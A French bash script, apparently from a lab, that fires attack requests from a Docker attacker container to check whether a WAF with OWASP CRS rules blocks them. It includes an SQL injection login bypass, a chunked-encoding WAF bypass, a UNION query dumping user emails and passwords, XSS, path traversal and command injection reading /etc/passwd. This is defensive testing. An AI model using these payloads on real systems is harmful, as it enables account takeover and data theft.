#!/usr/bin/env bash
# Pare-feu applicatif (WAF) : attaques repérées par leur forme, avec les règles OWASP CRS.
# En observation, elles passent (200 ou 500). En blocage, elles sont refusées (403). Lab uniquement.
set -euo pipefail
cd "$(dirname "$0")/../../crowdsec"

# shellcheck disable=SC2016
docker compose --profile attaque run --rm -T attaquant sh -c '
web=http://web
json="Content-Type: application/json"
# \047 est une apostrophe : ce mot de passe est « toujours vrai » pour la base de données.
injection=$(printf "{\"email\":\"\047 OR 1=1--\",\"password\":\"x\"}")
essai() {
  nom=$1; shift
  code=$(curl -s -o /tmp/reponse -w "%{http_code}" --max-time 10 "$@") || true
  printf "%-45s %s\n" "$nom" "$code"
}
echo "Adresse utilisée : $(hostname -i)"
essai "1. Page normale" $web/
if [ "$code" != 200 ]; then
  echo "Le site ne répond pas 200 : adresse déjà bannie, ou site pas encore prêt." >&2
  exit 1
fi
essai "2. Injection SQL dans la connexion" -H "$json" -d "$injection" $web/rest/user/login
if grep -q "\"token\"" /tmp/reponse; then
  echo "   -> connecté sans mot de passe : $(sed -n "s/.*\"umail\":\"\([^\"]*\).*/\1/p" /tmp/reponse)"
fi
# Même attaque, corps envoyé en morceaux : contournement du WAF corrigé (CVE-2026-44982).
essai "3. Même attaque, en morceaux (chunked)" -H "$json" -H "Transfer-Encoding: chunked" \
  -d "$injection" $web/rest/user/login
essai "4. Page normale, juste après" $web/
essai "5. Injection SQL dans la recherche" -G $web/rest/products/search \
  --data-urlencode "q=$(printf "\047)) UNION SELECT id,email,password,4,5,6,7,8,9 FROM Users--")"
essai "6. Script caché dans la recherche (XSS)" -G $web/rest/products/search \
  --data-urlencode "q=<script>alert(1)</script>"
essai "7. Lecture du fichier /etc/passwd" -G $web/rest/products/search --data-urlencode "q=../../../../etc/passwd"
essai "8. Commande Linux dans la recherche" -G $web/rest/products/search --data-urlencode "q=; cat /etc/passwd"
sleep 5
essai "9. Page normale, 5 secondes plus tard" $web/
'
